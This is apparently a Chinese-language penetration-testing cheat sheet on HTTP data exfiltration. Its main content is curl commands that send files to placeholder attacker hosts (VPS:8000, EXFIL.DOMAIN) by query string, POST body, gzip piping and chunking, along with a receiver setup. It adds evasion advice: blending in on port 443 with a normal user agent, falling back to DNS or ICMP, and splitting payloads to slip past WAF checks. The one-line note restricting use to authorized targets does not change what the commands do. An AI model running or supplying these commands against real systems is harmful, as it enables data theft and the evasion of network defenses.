# HTTP 外带

## 入口

最通用。先有可控接收端。

```bash
python3 -m http.server 8000
```

## 命令

| 目标 | 命令 |
|---|---|
| 起接收 | `python3 -m http.server 8000` |
| 带参数 | `curl "http://VPS:8000/?d="$(base64 f)` |
| POST 带体 | `curl -X POST -d @f http://VPS:8000/` |
| 分块 | `split -b 1024 f part_` 后逐块发 |
| 隐蔽 | 走 443 + 正常 UA |

```bash
curl -s -X POST https://EXFIL.DOMAIN/p --data-binary @FILE
gzip -c FILE | curl -s --data-binary @- https://EXFIL.DOMAIN/p
```

## 判据

| 判据 | 通过标准 |
|---|---|
| 收到请求 | 服务端日志有记录 |
| 内容完整 | 解码后与原文件一致 |
| 可重复 | 连发两次都到 |

服务端收到字节数与文件一致即通；分块从 8 KB 起试。

响应时间抖动小于 200 ms，说明未被限速。

分块要可重排，服务端按序号拼接后才算完整。

## 产出

接收命令 + 一条发送命令 + 解码结果。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 无请求 | 出网被限 | 换 DNS 或 ICMP |
| 内容截断 | 长度限制 | 分块发 |

出站只放 443 且做 SNI 检查；代理拦大文件；WAF 拦长 base64，改二进制或分片。

## 边界

只在授权目标上测试。
